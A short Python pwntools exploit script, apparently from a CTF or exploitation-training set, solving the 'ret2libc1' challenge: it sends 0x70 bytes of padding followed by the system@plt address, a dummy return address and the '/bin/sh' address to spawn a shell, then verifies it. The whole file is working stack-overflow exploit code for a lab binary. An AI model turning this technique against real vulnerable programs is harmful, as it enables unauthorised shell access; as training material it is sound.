#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc1：二进制里有 system@plt，也有 "/bin/sh" 字符串，
直接 ret 到 system@plt，栈上依次放返回地址和参数即可。

  system@plt = 0x08048460
  "/bin/sh"  = 0x08048720
"""
import os
import sys

from pwn import ELF, context, log, p32

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "..", "common"))
from exp_common import start, verify_shell  # noqa: E402

OFFSET = 0x70


def main():
    context.log_level = "info"
    elf = ELF("./bin/ret2libc1", checksec=False)
    system_plt = elf.plt["system"]
    binsh = next(elf.search(b"/bin/sh\x00"))
    log.info("system@plt=%#x binsh=%#x", system_plt, binsh)

    payload = b"A" * OFFSET + p32(system_plt) + p32(0xDEADBEEF) + p32(binsh)
    p = start("ret2libc1", "ret2libc1")
    p.sendline(payload)
    ok = verify_shell(p, "PWNED_ret2libc1")
    log.success("ret2libc1 %s", "成功" if ok else "失败")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
